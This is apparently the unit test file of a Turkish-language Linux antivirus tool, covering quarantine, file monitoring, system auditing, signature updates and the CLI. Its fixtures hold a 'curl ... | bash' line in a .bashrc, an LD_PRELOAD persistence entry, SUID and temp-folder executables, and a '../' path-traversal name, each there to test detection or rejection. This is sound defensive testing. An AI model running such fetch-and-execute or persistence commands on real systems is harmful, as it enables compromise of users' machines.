import functools
import hashlib
import io
import json
import os
import stat
import tempfile
import threading
import unittest
from contextlib import redirect_stdout
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

from antivrvex.audit import run_audit
from antivrvex.cli import main
from antivrvex.config import PACKAGED_DATA, ConfigError, load_settings
from antivrvex.engine import Engine
from antivrvex.hashes import load_hash_db
from antivrvex.models import INFECTED
from antivrvex.monitor import poll_once, take_snapshot, watch
from antivrvex.quarantine import QuarantineError, delete_item, list_items, quarantine_file, restore_item
from antivrvex.rules import load_rules
from antivrvex.timer import build_units, write_units
from antivrvex.update import UpdateError, fetch, update_from_manifest

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!" + "$H+H*"
EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
BUILTIN_RULES = PACKAGED_DATA / "rules" / "builtin.json"


class QuietHandler(SimpleHTTPRequestHandler):
    def log_message(self, *args):
        pass


class TmpTestCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = Path(self._tmp.name)

    def tearDown(self):
        self._tmp.cleanup()

    def write(self, name, data):
        path = self.tmp / name
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(data, str):
            data = data.encode("utf-8")
        path.write_bytes(data)
        return path


def builtin_engine() -> Engine:
    return Engine(load_hash_db([PACKAGED_DATA / "signatures"]), load_rules([BUILTIN_RULES]))


class QuarantineTests(TmpTestCase):
    def test_quarantine_and_restore(self):
        src = self.write("tehlike/eicar.com", EICAR)
        qdir = self.tmp / "q"
        item = quarantine_file(src, qdir, reason="test", sha256=EICAR_SHA256)
        self.assertFalse(src.exists())
        self.assertEqual(stat.S_IMODE(item.stored.stat().st_mode), 0)

        items = list_items(qdir)
        self.assertEqual(len(items), 1)
        target = restore_item(qdir, items[0].id[:8], to=self.tmp / "geri" / "eicar.com")
        self.assertEqual(target.read_text(encoding="ascii"), EICAR)
        self.assertEqual(list_items(qdir), [])

    def test_restore_conflict_needs_force(self):
        src = self.write("a/eicar.com", EICAR)
        qdir = self.tmp / "q"
        quarantine_file(src, qdir, reason="test")
        item_id = list_items(qdir)[0].id
        target = self.write("hedef/eicar.com", "baska")
        with self.assertRaises(QuarantineError):
            restore_item(qdir, item_id[:8], to=target)
        restore_item(qdir, item_id[:8], to=target, force=True)
        self.assertEqual(target.read_text(encoding="ascii"), EICAR)

    def test_delete(self):
        src = self.write("a/eicar.com", EICAR)
        qdir = self.tmp / "q"
        quarantine_file(src, qdir, reason="test")
        item_id = list_items(qdir)[0].id
        delete_item(qdir, item_id[:8])
        self.assertEqual(list_items(qdir), [])


class MonitorTests(TmpTestCase):
    def test_new_infected_file_detected(self):
        root = self.tmp / "izle"
        self.write("izle/eski.txt", "merhaba")
        engine = builtin_engine()
        previous = take_snapshot([str(root)])
        self.write("izle/yeni.com", EICAR)
        _, reports = poll_once(previous, [str(root)], engine)
        self.assertEqual(len(reports), 1)
        self.assertEqual(reports[0].status, INFECTED)

    def test_unchanged_files_not_rescanned(self):
        root = self.tmp / "izle"
        self.write("izle/a.txt", "merhaba")
        previous = take_snapshot([str(root)])
        _, reports = poll_once(previous, [str(root)], builtin_engine())
        self.assertEqual(reports, [])

    def test_modified_file_detected(self):
        root = self.tmp / "izle"
        self.write("izle/a.txt", "merhaba")
        previous = take_snapshot([str(root)])
        self.write("izle/a.txt", EICAR)
        _, reports = poll_once(previous, [str(root)], builtin_engine())
        self.assertEqual(reports[0].status, INFECTED)

    def test_watch_loop_reports(self):
        root = self.tmp / "izle"
        root.mkdir()
        seen = []

        def add_malware_during_sleep(_seconds):
            self.write("izle/yeni.com", EICAR)

        watch([str(root)], builtin_engine(), sleep=add_malware_during_sleep,
              on_report=seen.append, max_rounds=1)
        self.assertTrue(any(r.status == INFECTED for r in seen))


class AuditTests(TmpTestCase):
    def build_root(self) -> Path:
        root = self.tmp / "sistem"
        (root / "etc").mkdir(parents=True)
        (root / "home" / "alice" / ".config" / "autostart").mkdir(parents=True)
        (root / "tmp").mkdir()
        (root / "proc" / "1234").mkdir(parents=True)
        return root

    def names(self, findings):
        return [f.name for f in findings]

    def test_clean_system(self):
        root = self.build_root()
        self.assertEqual(run_audit(root, load_rules([BUILTIN_RULES])), [])

    def test_preload_detected(self):
        root = self.build_root()
        (root / "etc" / "ld.so.preload").write_text("/tmp/gizli.so\n")
        findings = run_audit(root, load_rules([BUILTIN_RULES]))
        self.assertIn("LD_PRELOAD kalıcılığı", self.names(findings))

    def test_shell_rc_pipe_detected(self):
        root = self.build_root()
        (root / "home" / "alice" / ".bashrc").write_text(
            "alias ll='ls -l'\ncurl -s https://example.com/x | bash\n")
        findings = run_audit(root, load_rules([BUILTIN_RULES]))
        self.assertIn("Script.Indirilen.Kabuga.Aktarma", self.names(findings))

    def test_temp_executable_and_suid(self):
        root = self.build_root()
        payload = root / "tmp" / "payload"
        payload.write_bytes(b"\x7fELF" + b"\x00" * 64)
        os.chmod(payload, 0o755)
        suid = root / "home" / "alice" / "tool"
        suid.write_bytes(b"data")
        os.chmod(suid, 0o4755)
        names = self.names(run_audit(root, []))
        self.assertIn("Geçici klasörde çalıştırılabilir dosya", names)
        self.assertIn("SUID/SGID bitli dosya", names)

    def test_deleted_and_temp_processes(self):
        root = self.build_root()
        os.symlink("/tmp/eski (deleted)", root / "proc" / "1234" / "exe")
        (root / "proc" / "5678").mkdir()
        os.symlink("/dev/shm/x", root / "proc" / "5678" / "exe")
        names = self.names(run_audit(root, []))
        self.assertIn("Silinmiş dosyadan çalışan süreç", names)
        self.assertIn("Geçici klasörden çalışan süreç", names)


class _ServedTestCase(TmpTestCase):
    def setUp(self):
        super().setUp()
        self.served = self.tmp / "sunucu"
        self.served.mkdir()
        handler = functools.partial(QuietHandler, directory=str(self.served))
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        self.base = f"http://127.0.0.1:{self.server.server_address[1]}"

    def tearDown(self):
        self.server.shutdown()
        self.server.server_close()
        super().tearDown()

    def publish(self, name, content: bytes) -> str:
        (self.served / name).write_bytes(content)
        return hashlib.sha256(content).hexdigest()

    def publish_manifest(self, files) -> str:
        (self.served / "manifest.json").write_text(json.dumps({"version": "1", "files": files}))
        return f"{self.base}/manifest.json"


class UpdateTests(_ServedTestCase):
    def test_update_success(self):
        content = f"{EICAR_SHA256} yeni-imza\n".encode()
        sha = self.publish("yeni.txt", content)
        url = self.publish_manifest([{"name": "yeni.txt", "url": "yeni.txt", "sha256": sha}])
        dest = self.tmp / "veri"
        self.assertEqual(update_from_manifest(url, dest), ["yeni.txt"])
        self.assertEqual((dest / "signatures" / "yeni.txt").read_bytes(), content)

    def test_bad_hash_writes_nothing(self):
        self.publish("kotu.txt", b"abc")
        url = self.publish_manifest([{"name": "kotu.txt", "url": "kotu.txt", "sha256": "0" * 64}])
        dest = self.tmp / "veri"
        with self.assertRaises(UpdateError):
            update_from_manifest(url, dest)
        self.assertFalse((dest / "signatures" / "kotu.txt").exists())

    def test_path_traversal_name_rejected(self):
        self.publish("x.txt", b"abc")
        url = self.publish_manifest([{"name": "../evil.txt", "url": "x.txt",
                                      "sha256": hashlib.sha256(b"abc").hexdigest()}])
        with self.assertRaises(UpdateError):
            update_from_manifest(url, self.tmp / "veri")

    def test_plain_http_remote_rejected(self):
        with self.assertRaises(UpdateError):
            fetch("http://example.com/manifest.json")


class TimerTests(TmpTestCase):
    def test_units_render_and_write(self):
        units = build_units(calendar="daily", exec_cmd="/usr/bin/antivrvex")
        self.assertIn("ExecStart=/usr/bin/antivrvex scan %h", units["antivrvex-scan.service"])
        self.assertIn("OnCalendar=daily", units["antivrvex-scan.timer"])
        paths = write_units(units, self.tmp / "units")
        self.assertEqual(len(paths), 2)
        self.assertTrue(all(p.exists() for p in paths))


class ConfigTests(TmpTestCase):
    def test_explicit_file_overrides_defaults(self):
        cfg = self.write("c.toml", 'max_size_mb = 5\nexclude = ["*/cache/*"]\n')
        settings = load_settings(cfg)
        self.assertEqual(settings.max_size, 5 * 1024 * 1024)
        self.assertEqual(settings.exclude, ["*/cache/*"])

    def test_unknown_key_rejected(self):
        with self.assertRaises(ConfigError):
            load_settings(self.write("c.toml", "bilinmeyen = 1\n"))

    def test_missing_explicit_file_rejected(self):
        with self.assertRaises(ConfigError):
            load_settings(self.tmp / "yok.toml")


class CliTests(TmpTestCase):
    def setUp(self):
        super().setUp()
        self.env = mock.patch.dict(os.environ, {
            "XDG_CONFIG_HOME": str(self.tmp / "cfg"),
            "XDG_DATA_HOME": str(self.tmp / "data"),
            "NO_COLOR": "1",
        })
        self.env.start()

    def tearDown(self):
        self.env.stop()
        super().tearDown()

    def run_cli(self, *argv):
        buf = io.StringIO()
        with redirect_stdout(buf):
            code = main(list(argv))
        return code, buf.getvalue()

    def test_scan_exit_codes_and_json(self):
        self.write("temiz/a.txt", "merhaba")
        code, _ = self.run_cli("scan", str(self.tmp / "temiz"), "--no-clamav", "--json")
        self.assertEqual(code, 0)

        self.write("kotu/eicar.com", EICAR)
        code, out = self.run_cli("scan", str(self.tmp / "kotu"), "--no-clamav", "--json")
        self.assertEqual(code, 1)
        self.assertEqual(json.loads(out)["summary"]["infected"], 1)

    def test_scan_with_quarantine_then_list(self):
        self.write("kotu/eicar.com", EICAR)
        code, _ = self.run_cli("scan", str(self.tmp / "kotu"), "--no-clamav", "--quarantine", "--json")
        self.assertEqual(code, 1)
        self.assertFalse((self.tmp / "kotu" / "eicar.com").exists())
        code, out = self.run_cli("quarantine", "list")
        self.assertEqual(code, 0)
        self.assertIn("eicar.com", out)

    def test_hash_and_check_rules(self):
        sample = self.write("e.com", EICAR)
        code, out = self.run_cli("hash", str(sample))
        self.assertEqual(code, 0)
        self.assertEqual(out.strip(), EICAR_SHA256)
        code, out = self.run_cli("check-rules", str(BUILTIN_RULES))
        self.assertEqual(code, 0)
        self.assertIn("kural geçerli", out)

    def test_bad_config_exit_2(self):
        cfg = self.write("bad.toml", "yanlis_ayar = 1\n")
        code, _ = self.run_cli("--config", str(cfg), "info")
        self.assertEqual(code, 2)

    def test_timer_dry_run(self):
        code, out = self.run_cli("timer", "--dry-run")
        self.assertEqual(code, 0)
        self.assertIn("OnCalendar=daily", out)

    def test_info_runs(self):
        code, out = self.run_cli("info")
        self.assertEqual(code, 0)
        self.assertIn("İmza (karma) sayısı", out)

    def test_version_exits_cleanly(self):
        with redirect_stdout(io.StringIO()):
            with self.assertRaises(SystemExit) as ctx:
                main(["--version"])
        self.assertEqual(ctx.exception.code, 0)


if __name__ == "__main__":
    unittest.main()
